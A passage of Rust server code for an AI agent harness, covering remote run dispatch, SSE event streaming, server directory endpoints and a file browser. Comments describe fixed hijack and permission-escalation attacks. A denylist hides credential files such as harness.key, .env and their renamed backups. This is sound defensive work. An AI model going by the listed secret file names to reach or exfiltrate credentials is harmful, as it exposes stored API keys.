        Err(ApiError::from((
                StatusCode::NOT_FOUND,
                format!("Session '{}' not found", id),
            )))
    }
}

pub async fn delete_session_handler(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    if state.delete_session(&id).await {
        Ok(Json(serde_json::json!({ "status": "deleted", "id": id })))
    } else {
        Err(ApiError::from((StatusCode::NOT_FOUND, "Session not found".to_string())))
    }
}

// ============================================================================
// Multi-Server Directory & Remote Server Execution Endpoints
// ============================================================================

pub async fn list_servers(State(state): State<AppState>) -> Json<serde_json::Value> {
    let conf = state.config.read().await;
    // Never return stored api_tokens; clients send `SECRET_REDACTED` back unchanged.
    let mut servers = conf.servers.clone();
    for s in servers.iter_mut() {
        s.redact_secrets();
    }
    Json(serde_json::json!({
        "active_server_id": conf.active_server_id,
        "servers": servers
    }))
}

pub async fn save_server(
    State(state): State<AppState>,
    Json(mut srv): Json<crate::config::ServerNodeConfig>,
) -> Result<Json<crate::config::ServerNodeConfig>, ApiError> {
    srv.id = srv.id.trim().to_string();
    srv.name = srv.name.trim().to_string();
    srv.url = srv.url.trim().trim_end_matches('/').to_string();
    if srv.id.is_empty() {
        srv.id = format!("srv_{}", chrono::Utc::now().timestamp_millis());
    }
    if srv.name.is_empty() {
        srv.name = srv.id.clone();
    }
    if srv.url.is_empty() {
        return Err(ApiError::from((StatusCode::BAD_REQUEST, "Server URL cannot be empty".to_string())));
    }

    {
        let mut conf = state.config.write().await;
        // Preserve a stored token when the client echoes the redacted placeholder.
        if let Some(existing) = conf.servers.iter().find(|s| s.id == srv.id) {
            srv.restore_secrets(existing);
        }
        if srv.is_default {
            for s in &mut conf.servers {
                s.is_default = false;
            }
            conf.active_server_id = srv.id.clone();
        }
        if let Some(pos) = conf.servers.iter().position(|s| s.id == srv.id) {
            conf.servers[pos] = srv.clone();
        } else {
            conf.servers.push(srv.clone());
        }
    }
    state.bump_config_revision().await;
    state.persist_config().await;
    if let Some(ref db) = state.db {
        let _ = db.upsert_server(&srv);
    }
    let mut out = srv;
    out.redact_secrets();
    Ok(Json(out))
}

pub async fn delete_server(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    if id == "local" {
        return Err(ApiError::from((StatusCode::BAD_REQUEST, "Cannot delete the built-in local server.".to_string())));
    }
    {
        let mut conf = state.config.write().await;
        let orig = conf.servers.len();
        conf.servers.retain(|s| s.id != id);
        if conf.servers.len() == orig {
            return Err(ApiError::from((StatusCode::NOT_FOUND, format!("Server '{}' not found", id))));
        }
        if conf.active_server_id == id {
            conf.active_server_id = "local".to_string();
        }
    }
    state.bump_config_revision().await;
    state.persist_config().await;
    if let Some(ref db) = state.db {
        let _ = db.delete_server(&id);
    }
    Ok(Json(serde_json::json!({ "status": "deleted", "id": id })))
}

pub async fn set_active_server(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let mut found = false;
    {
        let mut conf = state.config.write().await;
        if conf.servers.iter().any(|s| s.id == id) {
            conf.active_server_id = id.clone();
            for s in &mut conf.servers {
                s.is_default = s.id == id;
            }
            found = true;
        }
    }
    if !found {
        return Err(ApiError::from((StatusCode::NOT_FOUND, "Server not found".to_string())));
    }
    state.bump_config_revision().await;
    state.persist_config().await;
    Ok(Json(serde_json::json!({ "active_server_id": id })))
}

pub async fn check_server_health(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let srv = {
        let conf = state.config.read().await;
        conf.servers.iter().find(|s| s.id == id).cloned()
    }
    .ok_or((StatusCode::NOT_FOUND, "Server not found".to_string()))?;

    if srv.id == "local" || srv.url.starts_with("local://") {
        let reg = state.get_registry_snapshot().await;
        let conf = state.config.read().await;
        return Ok(Json(serde_json::json!({
            "online": true,
            "ok": true,
            "server_id": "local",
            "name": srv.name,
            "sandbox_root": conf.sandbox_root.display().to_string(),
            "tools_count": reg.get_contracts().len()
        })));
    }

    match crate::remote::probe_remote_server(&srv).await {
        Ok(mut info) => {
            if let Some(obj) = info.as_object_mut() {
                obj.insert("online".to_string(), serde_json::json!(true));
                obj.insert("ok".to_string(), serde_json::json!(true));
            }
            Ok(Json(info))
        }
        Err(err) => Ok(Json(serde_json::json!({
            "online": false,
            "ok": false,
            "server_id": srv.id,
            "name": srv.name,
            "error": err
        }))),
    }
}

pub async fn server_info(State(state): State<AppState>) -> Json<serde_json::Value> {
    let conf = state.config.read().await.clone();
    let reg = state.get_registry_snapshot().await;
    let tools: Vec<String> = reg
        .get_contracts()
        .into_iter()
        .map(|c| c.name)
        .collect();
    let active_runs = {
        let runs = state.server_runs.read().await;
        runs.values().filter(|r| r.status == "running").count()
    };
    let sid = if conf.server_identity.trim().is_empty() {
        "local".to_string()
    } else {
        conf.server_identity.clone()
    };
    Json(serde_json::json!({
        "server_id": sid,
        "name": format!("Harness Execution Server ({})", sid),
        "version": env!("CARGO_PKG_VERSION"),
        "sandbox_root": conf.sandbox_root.display().to_string(),
        "tools_count": tools.len(),
        "tools": tools,
        "active_runs": active_runs,
        // Auditable posture: what a dispatched run will actually be allowed to
        // do here. A client used to be able to override this per-run.
        "permission_mode": conf.permissions.mode.as_str(),
        "privileged_shell": conf.allow_privileged_shell,
    }))
}

/// True when `candidate` grants strictly more than `server`.
///
/// The ordering the harness enforces, most permissive first:
/// `ReadOnly < Safe < Auto < Autonomous < Yolo`. A client-dispatched run may only
/// ever run at the server's own strictness or stricter - a remote caller must not
/// be able to widen the operator's policy.
fn permission_mode_is_looser(
    candidate: crate::config::PermissionMode,
    server: crate::config::PermissionMode,
) -> bool {
    fn rank(mode: crate::config::PermissionMode) -> u8 {
        match mode {
            crate::config::PermissionMode::Yolo => 4,
            crate::config::PermissionMode::Autonomous => 3,
            crate::config::PermissionMode::Auto => 2,
            crate::config::PermissionMode::Safe => 1,
            crate::config::PermissionMode::ReadOnly => 0,
        }
    }
    rank(candidate) > rank(server)
}

/// Roots a remote execution server is willing to grant a client-dispatched run.
///
/// The server owns its filesystem scope. A client root is granted only when it
/// exists on this host AND is inside the server's sandbox, its own
/// `extra_access_roots`, or its `remote_root_allowlist`. A root that exists but
/// falls outside those is refused (never silently dropped), so a multi-folder
/// project either works end-to-end or fails with an actionable message.
pub fn resolve_remote_run_roots(
    server_conf: &HarnessConfig,
    requested: &[PathBuf],
) -> Result<(Vec<PathBuf>, Vec<PathBuf>), String> {
    let mut bases: Vec<PathBuf> = Vec::new();
    for base in std::iter::once(&server_conf.sandbox_root)
        .chain(server_conf.extra_access_roots.iter())
        .chain(server_conf.remote_root_allowlist.iter())
    {
        if let Ok(canon) = std::fs::canonicalize(base) {
            if !bases.iter().any(|b| b == &canon) {
                bases.push(canon);
            }
        }
    }
    let mut granted: Vec<PathBuf> = Vec::new();
    let mut missing: Vec<PathBuf> = Vec::new();
    let mut denied: Vec<PathBuf> = Vec::new();
    for root in requested {
        match std::fs::canonicalize(root) {
            Ok(canon) => {
                if bases.iter().any(|base| canon.starts_with(base)) {
                    if !granted.iter().any(|g| g == &canon) {
                        granted.push(canon);
                    }
                } else if !denied.iter().any(|d| d == root) {
                    denied.push(root.clone());
                }
            }
            Err(_) => {
                // A folder that does not exist on the server host cannot be
                // used there; report it so the client can tell "different
                // machine" apart from "not permitted".
                if !missing.iter().any(|m| m == root) {
                    missing.push(root.clone());
                }
            }
        }
    }
    if !denied.is_empty() {
        let identity = if server_conf.server_identity.trim().is_empty() {
            "local"
        } else {
            server_conf.server_identity.trim()
        };
        return Err(format!(
            "Execution server '{}' is not allowed to access {} on its host. \
             Add the shared folder to the server's `remote_root_allowlist` (or \
             `extra_access_roots`) and retry.",
            identity,
            denied
                .iter()
                .map(|p| p.display().to_string())
                .collect::<Vec<_>>()
                .join(", ")
        ));
    }
    Ok((granted, missing))
}

pub async fn start_server_run(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
    Json(payload): Json<crate::remote::RemoteRunRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    // Dispatching a run IS using this server, so the caller's scope must name
    // it. Without this an account scoped to s1 could drive s2 by sending the
    // run to s2's execution endpoint.
    require_server_scope(
        &current_principal(&state, &headers, attached.as_ref().map(|e| &e.0)),
        &this_server_id(&state).await,
    )?;
    let run_id = payload.run_id.clone();
    let session_id = payload.session_id.clone();
    // Release runs that finished more than 10 minutes ago (late SSE reconnects
    // still work); without this the map and its histories grew forever.
    state
        .prune_finished_server_runs(Duration::from_secs(600))
        .await;

    // The client sends its approved access roots in `config`. Decide which of them
    // this server may actually grant BEFORE registering the run, so a refusal is a
    // clear 409 rather than a run that silently loses folders.
    //
    // Only `extra_access_roots` is requested: the caller fills it with exactly the
    // folders the run needs (`spawn_session_turn` puts every folder of the
    // session's project in there, which is what multi-folder projects rely on).
    // Requesting the client's `sandbox_root` as well breaks subagent dispatch -
    // a nested run inherits its PARENT's sandbox, which is a path on the parent's
    // host, not on this one - and iterating the whole `projects` registry
    // validated unrelated folders (the default project beside the executable,
    // every other project the client knows about) and refused the whole run for
    // folders it never touches.
    let server_conf = state.config.read().await.clone();
    let requested_roots: Vec<PathBuf> = payload.config.extra_access_roots.clone();
    let (granted_roots, missing_roots) = resolve_remote_run_roots(&server_conf, &requested_roots)
        .map_err(|e| (StatusCode::CONFLICT, e))?;

    let (tx, _) = broadcast::channel(256);
    let cancel_notify = Arc::new(tokio::sync::Notify::new());
    let steer_inbox = Arc::new(TokioMutex::new(VecDeque::new()));

    {
        let mut runs = state.server_runs.write().await;
        // SECURITY (H2): `run_id` is client-chosen, and the insert used to
        // overwrite unconditionally. A client that observed or guessed another
        // client's id destroyed its whole handle - the final answer, the updated
        // messages, and the cancellation token, so the victim could no longer
        // stop its own run - and its SSE stream then re-read a handle that is
        // still `"running"`, finds no terminal status, and spins forever. A
        // collision is now a 409 instead of a silent hijack.
        if runs.contains_key(&run_id) {
            return Err(ApiError::from((                StatusCode::CONFLICT,
                format!("run_id '{}' is already in use on this server", run_id),)));
        }
        runs.insert(
            run_id.clone(),
            crate::state::ServerRunHandle {
                run_id: run_id.clone(),
                session_id: session_id.clone(),
                status: "running".to_string(),
                cancel_notify: cancel_notify.clone(),
                steer_inbox: steer_inbox.clone(),
                event_tx: tx.clone(),
                history: Vec::new(),
                history_bytes: 0,
                updated_messages: None,
                final_answer: None,
                error: None,
                finished_at: None,
            },
        );
    }

    // Ensure a SwarmBoard exists on this server for the session so local/remote subagents coordinate cleanly.
    let _ = state.get_or_create_swarm(&session_id).await;

    let state_bg = state.clone();
    let granted_for_task = granted_roots.clone();
    tokio::spawn(async move {
        let mut run_conf = payload.config.clone();
        // Each execution server operates within its own configured sandbox workspace.
        run_conf.sandbox_root = server_conf.sandbox_root.clone();
        // SECURITY: the ONLY authoritative filesystem scope on this server is its
        // own. `payload.config` is client-supplied, so its `extra_access_roots`
        // and `projects` are never folded in verbatim. Client roots that passed
        // `resolve_remote_run_roots` (existing AND inside the server's
        // sandbox/allowlist) are added; everything else was already refused.
        run_conf.extra_access_roots = server_conf.extra_access_roots.clone();
        for root in &granted_for_task {
            if !run_conf.extra_access_roots.iter().any(|r| r == root) {
                run_conf.extra_access_roots.push(root.clone());
            }
        }
        run_conf.projects = server_conf.projects.clone();
        // SECURITY (H1): the same argument that applies to the sandbox applies to the
        // permission policy. `payload.config` is client-supplied, so a token
        // holder could dispatch a run carrying `permissions.mode: yolo` and have
        // every tool - including `bash` when the operator enabled the privileged
        // shell - auto-approved on the server host with no prompt, while the
        // server operator's own Safe-mode policy was discarded. The policy and
        // the resource caps are now taken from the server too; only `read_only`
        // (a tightening) is honoured from the payload, and a client can never
        // *loosen* the effective mode.
        run_conf.permissions = server_conf.permissions.clone();
        run_conf.knowledge_only = false;
        run_conf.max_iterations = server_conf.max_iterations;
        run_conf.max_tool_output_bytes = server_conf.max_tool_output_bytes;
        run_conf.tool_timeout_secs = server_conf.tool_timeout_secs;
        // MCP servers run INSIDE the server process, so they are the server's.
        // (The tool registry is already built from the server's own config, so
        // this is about not letting a client shape the outbound surface.)
        run_conf.mcp_servers = server_conf.mcp_servers.clone();
        // NOTE: the model/provider/credential surface stays client-supplied. In a
        // client/server cluster the client owns the model subscription and the
        // server only executes - that is the documented split, and pinning the
        // server's own (usually empty) provider config here would break every
        // real dispatch.
        if payload.read_only {
            run_conf.permissions.mode = crate::config::PermissionMode::ReadOnly;
        }
        if permission_mode_is_looser(run_conf.permissions.mode, server_conf.permissions.mode) {
            run_conf.permissions.mode = server_conf.permissions.mode;
        }
        // Never carry a client's update/identity/config-scope state onto the
        // server: the shell flag, the pin, the updater repo, the DB override and
        // the remote-root allowlist are all server-owned.
        run_conf.allow_privileged_shell = server_conf.allow_privileged_shell;
        run_conf.update_pin_version = server_conf.update_pin_version.clone();
        run_conf.update_repo = server_conf.update_repo.clone();
        run_conf.remote_root_allowlist = server_conf.remote_root_allowlist.clone();
        run_conf.db_path = None;
        run_conf.mock_mode = payload.use_mock || server_conf.mock_mode;
        if !server_conf.server_identity.trim().is_empty() {
            run_conf.server_identity = server_conf.server_identity.clone();
        }

        let sandbox = run_conf.sandbox_root.clone();
        let registry = state_bg.get_registry_snapshot().await;
        let model: Arc<dyn ModelAdapter> = if payload.use_mock || run_conf.mock_mode {
            Arc::new(MockClient)
        } else if is_google_search_model(&run_conf.model) {
            Arc::new(GoogleSearchClient::new())
        } else {
            Arc::new(OpenAiClient::new(run_conf.clone()))
        };

        let mut runner = AgentLoopRunner::new(
            session_id.clone(),
            payload.task,
            run_conf,
            registry,
            model,
            Some(state_bg.clone()),
        )
        .with_sandbox(sandbox)
        .with_cancel_notify(cancel_notify)
        .with_prior_messages(payload.prior_messages)
        .with_task_attachments(payload.attachments)
        .with_steer_inbox(steer_inbox)
        // The session row (when this server has one for the id) is the mode
        // truth; a run dispatched for an unknown session stays in normal mode.
        .with_modify_mode(
            state_bg
                .session_modify_mode(&session_id)
                .await
                .unwrap_or(false),
        );

        if let Some(ref ag_id) = payload.agent_id {
            runner = runner.with_subagent(
                ag_id.clone(),
                payload.role.unwrap_or_else(|| "worker".to_string()),
                payload.parent_id,
                payload.depth,
            );
        }

        let (evt_tx, mut evt_rx) = mpsc::channel::<HarnessEvent>(128);
        let join = tokio::spawn(async move { runner.run_with_messages(evt_tx).await });

        while let Some(evt) = evt_rx.recv().await {
            {
                let mut runs = state_bg.server_runs.write().await;
                if let Some(h) = runs.get_mut(&run_id) {
                    // Keep a bounded replay buffer for reconnecting SSE clients.
                    // A long run can emit thousands of deltas; retaining them all
                    // used to pin tens of MB per run for the life of the process.
                    const MAX_HISTORY_EVENTS: usize = 500;
                    const MAX_HISTORY_BYTES: usize = 4 * 1024 * 1024;
                    if h.history.len() < MAX_HISTORY_EVENTS {
                        let len = serde_json::to_string(&evt)
                            .map(|s| s.len())
                            .unwrap_or(0);
                        if h.history_bytes + len <= MAX_HISTORY_BYTES {
                            h.history_bytes += len;
                            h.history.push(evt.clone());
                        }
                    }
                    // A headless execution server has no browser attached, so
                    // its usage is never read off a stream by a human. Same
                    // ledger the web router reports from, keyed by run id.
                    record_cost_event(&run_id, &evt);
                    let _ = h.event_tx.send(evt);
                }
            }
        }

        let res = join.await;
        let mut runs = state_bg.server_runs.write().await;
        if let Some(h) = runs.get_mut(&run_id) {
            match res {
                Ok(Ok((ans, msgs))) => {
                    h.status = "completed".to_string();
                    h.final_answer = Some(ans);
                    h.updated_messages = Some(msgs);
                }
                Ok(Err(err)) => {
                    h.status = "error".to_string();
                    h.error = Some(err);
                }
                Err(je) => {
                    h.status = "error".to_string();
                    h.error = Some(format!("Server run task panicked: {}", je));
                }
            }
            h.finished_at = Some(std::time::Instant::now());
        }
        drop(runs);

        // Release the run (and its swarm board) after the grace period instead
        // of leaking it for the life of the server. The client has long since
        // received `run_finished`; this only affects a late reconnect.
        let cleanup = state_bg.clone();
        let cleanup_run = run_id.clone();
        tokio::spawn(async move {
            tokio::time::sleep(Duration::from_secs(610)).await;
            cleanup.remove_server_run(&cleanup_run).await;
        });
    });

    Ok(Json(serde_json::json!({
        "run_id": payload.run_id,
        "status": "running",
        "granted_roots": granted_roots,
        "missing_roots": missing_roots
    })))
}

pub async fn stream_server_run_events(
    State(state): State<AppState>,
    Path(run_id): Path<String>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
) -> Result<Sse<impl futures_util::Stream<Item = Result<Event, Infallible>>>, ApiError> {
    // Watching a run on this server is using this server; the same scope gate
    // as dispatching one applies.
    require_server_scope(
        &current_principal(&state, &headers, attached.as_ref().map(|e| &e.0)),
        &this_server_id(&state).await,
    )?;
    let (rx, snapshot, initial_done) = {
        let runs = state.server_runs.read().await;
        let h = runs
            .get(&run_id)
            .ok_or((StatusCode::NOT_FOUND, "Run not found".to_string()))?;
        let done = if h.status != "running" {
            Some(crate::remote::RemoteRunFinished {
                status: h.status.clone(),
                final_answer: h.final_answer.clone().unwrap_or_default(),
                error: h.error.clone(),
                updated_messages: h.updated_messages.clone().unwrap_or_default(),
            })
        } else {
            None
        };
        (h.event_tx.subscribe(), h.history.clone(), done)
    };

    let state_c = state.clone();
    let rid_c = run_id.clone();

    let s = async_stream_unfold_run(state_c, rid_c, rx, snapshot, initial_done);
    Ok(Sse::new(s).keep_alive(KeepAlive::new().interval(Duration::from_secs(10))))
}

/// Build the SSE stream for one remote run. Public so the stream's termination
/// contract can be tested directly (a stream whose run handle has disappeared
/// must end rather than spin).
pub fn async_stream_unfold_run(
    state: AppState,
    run_id: String,
    rx: broadcast::Receiver<HarnessEvent>,
    snapshot: Vec<HarnessEvent>,
    initial_done: Option<crate::remote::RemoteRunFinished>,
) -> impl futures_util::Stream<Item = Result<Event, Infallible>> {
    struct StreamState {
        state: AppState,
        run_id: String,
        rx: broadcast::Receiver<HarnessEvent>,
        pending: VecDeque<HarnessEvent>,
        initial_done: Option<crate::remote::RemoteRunFinished>,
        finished_sent: bool,
    }

    let init = StreamState {
        state,
        run_id,
        rx,
        pending: VecDeque::from(snapshot),
        initial_done,
        finished_sent: false,
    };

    stream::unfold(init, |mut st| async move {
        if st.finished_sent {
            return None;
        }
        if let Some(evt) = st.pending.pop_front() {
            let json_data = serde_json::to_string(&evt).unwrap_or_default();
            return Some((Ok(Event::default().data(json_data)), st));
        }
        if let Some(fin) = st.initial_done.take() {
            st.finished_sent = true;
            let fin_json = serde_json::to_string(&fin).unwrap_or_default();
            return Some((Ok(Event::default().event("run_finished").data(fin_json)), st));
        }

        loop {
            match tokio::time::timeout(Duration::from_secs(1), st.rx.recv()).await {
                Ok(Ok(evt)) => {
                    let json_data = serde_json::to_string(&evt).unwrap_or_default();
                    return Some((Ok(Event::default().data(json_data)), st));
                }
                Ok(Err(tokio::sync::broadcast::error::RecvError::Lagged(missed))) => {
                    // A slow subscriber is not a reason to lie. The broadcast
                    // dropped `missed` events; silently continuing lost deltas
                    // with no indicator on the client. Tell it, then keep
                    // draining from the oldest event still retained.
                    let json_data =
                        serde_json::to_string(&lagged_run_stream_event(missed)).unwrap_or_default();
                    return Some((Ok(Event::default().data(json_data)), st));
                }
                // No event within the poll window: keep waiting, UNLESS the run
                // has already reached a terminal status. That second half is the
                // normal path - a finished run keeps its handle (and therefore its
                // sender) alive for the reconnect grace period, so the broadcast
                // never reports Closed here. Without this check the stream never
                // ends and the client waits forever for `run_finished`.
                Err(_) => {
                    let fin = terminal_finished(&st.state, &st.run_id);
                    if let Some(fin) = fin {
                        st.finished_sent = true;
                        let fin_json = serde_json::to_string(&fin).unwrap_or_default();
                        return Some((Ok(Event::default().event("run_finished").data(fin_json)), st));
                    }
                    continue;
                }
                // The sender is gone: the handle was pruned, removed, or
                // overwritten by a duplicate run_id. Emit the terminal payload
                // when there is one, and end the stream either way.
                //
                // Before, neither case ended it: the `loop` iterated,
                // `rx.recv()` returned `Closed` again, and the task spun at ~4 Hz
                // for the life of the process, re-acquiring the `server_runs`
                // read lock on every pass. N such streams wedged the server.
                Ok(Err(tokio::sync::broadcast::error::RecvError::Closed)) => {
                    if let Some(fin) = terminal_finished(&st.state, &st.run_id) {
                        st.finished_sent = true;
                        let fin_json = serde_json::to_string(&fin).unwrap_or_default();
                        return Some((Ok(Event::default().event("run_finished").data(fin_json)), st));
                    }
                    return None;
                }
            }
        }
    })
}

/// What a lagged run-stream subscriber is sent instead of a silent gap.
///
/// The session stream answers `Lagged` with a synthetic `StreamResync`, but the
/// client of THIS stream (`remote.rs`) only forwards names it can parse as a
/// `HarnessEvent` - `StreamResync` is not one, so copying that shape here would
/// fix the drop on paper and still leave the user uninformed. A `Warning` is a
/// real `HarnessEvent` the UI renders, and the run's event history is replayed
/// to a reconnecting client, so the message names that as the remedy.
fn lagged_run_stream_event(missed: u64) -> HarnessEvent {
    HarnessEvent::Warning {
        message: format!(
            "The run event stream fell behind and {missed} event(s) were dropped. \
             Reconnect to this run's event stream to replay its history."
        ),
    }
}

/// The terminal payload of a remote run, if it has finished.
fn terminal_finished(
    state: &AppState,
    run_id: &str,
) -> Option<crate::remote::RemoteRunFinished> {
    let runs = state.server_runs.try_read().ok()?;
    let h = runs.get(run_id)?;
    if h.status == "running" {
        return None;
    }
    Some(crate::remote::RemoteRunFinished {
        status: h.status.clone(),
        final_answer: h.final_answer.clone().unwrap_or_default(),
        error: h.error.clone(),
        updated_messages: h.updated_messages.clone().unwrap_or_default(),
    })
}

pub async fn stop_server_run(
    State(state): State<AppState>,
    Path(run_id): Path<String>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
) -> Result<Json<serde_json::Value>, ApiError> {
    require_server_scope(
        &current_principal(&state, &headers, attached.as_ref().map(|e| &e.0)),
        &this_server_id(&state).await,
    )?;
    let session_id = {
        let mut runs = state.server_runs.write().await;
        let h = runs
            .get_mut(&run_id)
            .ok_or((StatusCode::NOT_FOUND, "Run not found".to_string()))?;
        h.cancel_notify.notify_one();
        if h.status == "running" {
            h.status = "stopped".to_string();
            h.finished_at = Some(std::time::Instant::now());
        }
        h.session_id.clone()
    };
    if let Some(swarm) = state.get_session_swarm(&session_id).await {
        swarm.cancel_all_subagents().await;
    }
    Ok(Json(serde_json::json!({ "status": "stopped", "run_id": run_id })))
}

#[derive(Deserialize)]
pub struct SteerServerRunRequest {
    pub content: String,
}

pub async fn steer_server_run(
    State(state): State<AppState>,
    Path(run_id): Path<String>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
    Json(payload): Json<SteerServerRunRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    require_server_scope(
        &current_principal(&state, &headers, attached.as_ref().map(|e| &e.0)),
        &this_server_id(&state).await,
    )?;
    let inbox = {
        let runs = state.server_runs.read().await;
        let h = runs
            .get(&run_id)
            .ok_or((StatusCode::NOT_FOUND, "Run not found".to_string()))?;
        // A finished run has no reader left for its inbox, so answering
        // "steered" would be a success that did nothing. Refuse instead.
        if h.status != "running" {
            return Err(ApiError::from((
                StatusCode::CONFLICT,
                format!("Run '{}' has already finished ({}).", run_id, h.status),
            )));
        }
        h.steer_inbox.clone()
    };
    inbox.lock().await.push_back(payload.content);
    Ok(Json(serde_json::json!({ "status": "steered", "run_id": run_id })))
}

#[derive(Deserialize)]
pub struct BrowseQuery {
    pub path: Option<String>,
    pub strict: Option<bool>,
}

#[derive(Serialize)]
pub struct BrowseEntry {
    pub name: String,
    pub path: String,
    pub is_dir: bool,
    pub size_bytes: Option<u64>,
    pub modified: Option<String>,
}

#[derive(Serialize)]
pub struct FavoritePath {
    pub name: String,
    pub path: String,
    pub icon: String,
}

#[derive(Serialize)]
pub struct BrowseResponse {
    pub current_path: String,
    pub parent_path: Option<String>,
    pub drives: Vec<String>,
    pub favorites: Vec<FavoritePath>,
    pub entries: Vec<BrowseEntry>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub notice: Option<String>,
}

/// Drives on this machine, plus the picker's favourites.
///
/// The favourites used to be fixed OS folders (cwd, Home, Downloads, Desktop,
/// Documents), which the round-9/10 confinement then refused on every click: the
/// picker advertised eleven roots it could not open, so a user who clicked *Desktop*
/// or *Home* got a red error each time. They are now derived from what the caller may
/// actually reach - the operator's floor plus every granted project folder - so every
/// entry opens.
async fn collect_drives_and_favorites(state: &AppState) -> (Vec<String>, Vec<FavoritePath>) {
    // `fs_allowed_roots` takes the config lock itself, so read it before taking it here.
    let roots = fs_allowed_roots(state).await;

    // Drives are offered only when something reachable lives on them. Listing every
    // mounted drive was the same "advertise what we refuse" problem the favourites
    // had: clicking an empty drive letter just produced a 403.
    let mut drives = Vec::new();
    for letter in b'A'..=b'Z' {
        let drive = format!("{}:\\", letter as char);
        if !std::path::Path::new(&drive).exists() {
            continue;
        }
        let prefix = std::path::PathBuf::from(&drive);
        if roots.iter().any(|r| r.starts_with(&prefix)) {
            drives.push(drive);
        }
    }

    let conf = state.config.read().await;

    let mut favorites: Vec<FavoritePath> = Vec::new();
    let mut seen: Vec<String> = Vec::new();
    let mut push = |name: String, path: &std::path::PathBuf, icon: &str| {
        let display = normalize_display_path(path);
        if display.is_empty() || seen.iter().any(|s| s == &display) {
            return;
        }
        seen.push(display.clone());
        favorites.push(FavoritePath {
            name,
            path: display,
            icon: icon.to_string(),
        });
    };

    // The operator's own workspace first, then every project folder (its extras
    // included, since those are reachable too), then any explicitly granted root.
    push("Workspace".to_string(), &conf.sandbox_root, "\u{1F680}");
    for proj in &conf.projects {
        push(proj.name.clone(), &proj.path, "\u{1F4C1}");
        for extra in &proj.extra_paths {
            let label = extra
                .file_name()
                .map(|n| n.to_string_lossy().to_string())
                .unwrap_or_else(|| proj.name.clone());
            push(label, extra, "\u{1F4C2}");
        }
    }
    for root in &roots {
        push(
            root.file_name()
                .map(|n| n.to_string_lossy().to_string())
                .unwrap_or_else(|| "Granted root".to_string()),
            root,
            "\u{1F517}",
        );
    }

    (drives, favorites)
}

/// Names the harness's own database and master key, however they are named.
///
/// The SQLCipher DB (plus its `-wal`/`-shm` siblings) and the AES master key live
/// inside `sandbox_root` on a default install, and `harness.key` is the
/// credential that decrypts every stored provider API key - so the file browser
/// must never surface it, under its own name or a renamed copy. Only the stem is
/// matched (`harness-key.db`, `harness.key.old`), so an ordinary user file whose
/// name merely *contains* "harness" (`harness-notes.txt`) still lists.
fn is_harness_secret_name(name: &str) -> bool {
    let (stem, rest) = match name.split_once('.') {
        Some(parts) => parts,
        None => return false,
    };
    if !stem.contains("harness") {
        return false;
    }
    rest.replace(['-', '_', ' '], ".")
        .split('.')
        .any(|part| {
            matches!(
                part,
                "db" | "key" | "wal" | "shm" | "env" | "sqlite" | "sqlite3" | "pem"
            )
        })
}

/// Backup/archive suffixes a renamed copy of a secret hides behind.
const SENSITIVE_BACKUP_SUFFIXES: [&str; 7] =
    [".bak", ".old", ".orig", ".save", ".tmp", ".backup", ".copy"];

/// Names the folder picker must never list.
///
/// The DB, its WAL/SHM siblings and the encryption key live next to the
/// executable. Browsing that directory used to expose them - and `harness.key`
/// is the credential that decrypts every stored API key.
fn is_sensitive_picker_entry(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    if lower == "harness.key" || lower == "harness.db" || lower == "harness.db-wal" || lower == "harness.db-shm" {
        return true;
    }
    lower.ends_with(".key") || lower == ".env" || lower.starts_with(".env.")
        || is_harness_secret_name(&lower)
}

/// Shared denylist for every UI-facing filesystem surface.
///
/// The folder picker, the workspace explorer's directory tree and the workspace
/// file reader all expose the same secrets to the same caller, so all three must
/// apply the same filter - and it must catch a *renamed* copy (`key-copy.key`,
/// `harness.db.bak`), not only the shipped literals.
fn is_sensitive_entry(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    if is_sensitive_picker_entry(&lower) {
        return true;
    }
    // Peel backup suffixes (`harness.key.old`, `harness.db.bak`) so a copy
    // stashed under a familiar name is still blocked, then re-check.
    let mut candidate: &str = &lower;
    while let Some(stripped) = SENSITIVE_BACKUP_SUFFIXES
        .iter()
        .find_map(|suffix| candidate.strip_suffix(suffix))
        .filter(|s| !s.is_empty())
    {
        if is_sensitive_picker_entry(stripped) {
            return true;
        }
        candidate = stripped;
    }
    is_harness_secret_name(candidate)
}

pub async fn browse_filesystem(
    State(state): State<AppState>,
    Query(query): Query<BrowseQuery>,
) -> Result<Json<BrowseResponse>, (StatusCode, Json<serde_json::Value>)> {
    let conf = state.config.read().await;
    let default_path = conf.sandbox_root.clone();
    drop(conf);

    let cwd = std::env::current_dir().unwrap_or_else(|_| std::path::PathBuf::from("."));
    let strict = query.strict.unwrap_or(false);
    let requested_raw = query.path.as_deref().map(|s| s.trim()).unwrap_or("");

    let mut candidate = if !requested_raw.is_empty() {
        // Normalize bare Windows drive like "C:" -> "C:\"
        let fixed = if requested_raw.len() == 2
            && requested_raw.as_bytes()[1] == b':'
            && requested_raw.as_bytes()[0].is_ascii_alphabetic()
        {
            format!("{}\\", requested_raw)
        } else {
            requested_raw.to_string()
        };
        let p = std::path::PathBuf::from(fixed);
        if p.is_absolute() { p } else { cwd.join(p) }
    } else {
        default_path.clone()
    };

    if candidate.is_file() {
        candidate = candidate.parent().unwrap_or(&candidate).to_path_buf();
    }

    let mut notice: Option<String> = None;
    if !candidate.exists() || !candidate.is_dir() {
        if strict {
            return Err(json_api_error(
                StatusCode::BAD_REQUEST,
                format!("Directory '{}' does not exist.", candidate.display()),
            ));
        }
        // Gracefully resolve to the nearest existing ancestor INSIDE the allowed
        // roots, else the sandbox. The walk used to consider any existing ancestor,
        // which made the 403 message a structure oracle: asking for a non-existent
        // path OUTSIDE the workspace revealed an existing out-of-workspace directory
